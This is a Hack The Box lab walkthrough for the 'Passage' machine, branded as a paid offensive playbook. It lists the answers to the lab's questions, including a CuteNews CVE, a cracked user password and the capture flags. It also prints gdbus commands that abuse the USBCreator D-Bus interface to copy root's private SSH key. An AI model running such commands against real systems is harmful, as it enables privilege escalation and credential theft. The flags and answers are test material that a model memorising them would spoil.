# ⚡ SecLabs Playbook: Passage

![SecLabs](https://img.shields.io/badge/SecLabs-Offensive%20Playbook-0ea5e9?style=flat-square) ![Platform](https://img.shields.io/badge/Lab-Hack%20The%20Box-22c55e?style=flat-square) ![OS](https://img.shields.io/badge/OS-Linux-f97316?style=flat-square) ![Difficulty](https://img.shields.io/badge/Tier-Medium-8b5cf6?style=flat-square)

> **SecLabs Guides Field Runbook** — Step-by-step offensive playbook for **Passage** (Hack The Box). Full interactive certification tracks and enterprise runbooks are available on **[seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)**.

---

## 0x01 · Lab Blueprint

| Field | Value |
| :--- | :--- |
| **Machine** | `Passage` |
| **Platform** | Hack The Box |
| **OS** | Linux |
| **Tier** | Medium |
| **CVE(s)** | N/A |
| **Initial Entry** | Public-Facing Network Service Exploitation |
| **Escalation Path** | Local Privilege Escalation |
| **Maintainer** | SecLabs Offensive Engineering |

---

## 0x02 · Kill-Chain Breakdown

| Stage | Phase | Focus |
| :---: | :--- | :--- |
| **01** | **Discovery** | Port scanning, daemon fingerprinting, and virtual-host/service mapping |
| **02** | **Enumeration** | Endpoint inspection, banner analysis, and credential/CVE discovery |
| **03** | **Foothold** | Public-Facing Network Service Exploitation |
| **04** | **Privilege Escalation** | Local Privilege Escalation |
| **05** | **Post-Exploitation** | Proof capture, lateral movement checks, and defensive validation |

---

## 0x03 · Execution Log & Evidence

> **Assessment Query / Target Milestone:** How many open TCP ports are listening on Passage?

* **Observed Evidence / Output:** 2

![step_01.png](./images/step_01.png)

> **Assessment Query / Target Milestone:** What anti-brute force software has been installed to protect the server?

* **Observed Evidence / Output:** Fail2Ban

![step_02.png](./images/step_02.png)

> **Assessment Query / Target Milestone:** What content management system (CMS) is being used to host the website?

* **Observed Evidence / Output:** cutenews

![step_03.png](./images/step_03.png)

> **Assessment Query / Target Milestone:** What version of CuteNews is running on Passage?

* **Observed Evidence / Output:** 2.1.2

![step_04.png](./images/step_04.png)

> **Assessment Query / Target Milestone:** What is the 2019 CVE ID for a remote code execution vulnerability in this version of CuteNews?

* **Observed Evidence / Output:** CVE-[**2019-11447**](https://nvd.nist.gov/vuln/detail/CVE-2019-11447)

![step_05.png](./images/step_05.png)

> **Assessment Query / Target Milestone:** What user is the webserver running as on Passage?

* **Observed Evidence / Output:** www-data

![step_06.png](./images/step_06.png)

> **Assessment Query / Target Milestone:** What is the paul user's password on Passage?

* **Observed Evidence / Output:** atlanta1

![step_07.png](./images/step_07.png)

![step_08.png](./images/step_08.png)

**Submit the flag located in the paul user's home directory.**

* **Observed Evidence / Output:** ec8e717f0ea2ee16ebfdd1ffcc9c024a

![step_09.png](./images/step_09.png)

![step_10.png](./images/step_10.png)

![step_11.png](./images/step_11.png)

> **Assessment Query / Target Milestone:** What is the value of the comment field in the public key in paul's `authorized_keys` file?

* **Observed Evidence / Output:** nadav@passage

![step_12.png](./images/step_12.png)

![step_13.png](./images/step_13.png)

![step_14.png](./images/step_14.png)

> **Assessment Query / Target Milestone:** The nadav user has a bunch of groups. Which one jumps out as a potentially quick way to get root?

* **Observed Evidence / Output:** sudo

![step_15.png](./images/step_15.png)

nadav can't run sudo without a password. However, there's a bug from 2019 discovered by Unit 42 that allows bypassing the password requirement for users in the sudoer group through the D-Bus interface of what software?

* **Observed Evidence / Output:** USBCreator

![step_16.png](./images/step_16.png)

![step_17.png](./images/step_17.png)

```jsx
Comprueba que estás en sudo y exposing la interfaz:

id
gdbus introspect --system --dest com.ubuntu.USBCreator --object-path /com/ubuntu/USBCreator | head
Copia la clave privada de root a /tmp usando D-Bus (arbitrary file read/write):

gdbus call --system \
  --dest com.ubuntu.USBCreator \
  --object-path /com/ubuntu/USBCreator \
  --method com.ubuntu.USBCreator.Image \
  /root/.ssh/id_rsa /tmp/root_id_rsa true
chmod 600 /tmp/root_id_rsa
```

**Submit the flag located in the root user's home directory.**

* **Observed Evidence / Output:** 65db98d4d91bcdc2ff456d97a1e8f59f

![step_18.png](./images/step_18.png)

---

## 0x04 · Hardening & Verification Matrix

| Vector | Remediation Control | Verification Command |
| :--- | :--- | :--- |
| **Public-Facing Network Service Exploitation** | Audit listening sockets via `ss -tulpn`, apply UFW / iptables rules, and patch daemon binaries. | `nmap -p- --open -T4 $TARGET_IP` |
| **Local Privilege Escalation** | Apply OS kernel security updates and implement centralized secret management. | `uname -r && apt-get -s upgrade | grep -i security` |

---

## 0x05 · MITRE ATT&CK Reference

| Tactic | Technique ID | Technique Name | Technical Application in Engagement |
| :--- | :--- | :--- | :--- |
| **Reconnaissance** | `T1595.002` | Active Scanning: Vulnerability Scanning | Automated and manual port scanning, banner grabbing, and service discovery |
| **Initial Access** | `T1190` | Exploit Public-Facing Application | Exploitation of exposed network/web service (Public-Facing Network Service Exploitation) |
| **Execution** | `T1059` | Command and Scripting Interpreter | Interactive reverse shell execution and remote command dispatch |
| **Privilege Escalation** | `T1068 / T1548` | Abuse Elevation Control Mechanism / Exploitation | Local elevation to administrative/root privileges (Local Privilege Escalation) |

---

### 🔐 Master Certification Runbooks (SecLabs Guides)

- 🌐 **Interactive Guides Portal:** [https://seclabs-guides.pages.dev](https://seclabs-guides.pages.dev)
- 🛒 **Instant License Store:** [https://seclabs-guides.myshoppex.io](https://seclabs-guides.myshoppex.io)
- 💬 **Telegram Support:** [@seclabs_support](https://t.me/seclabs_support)
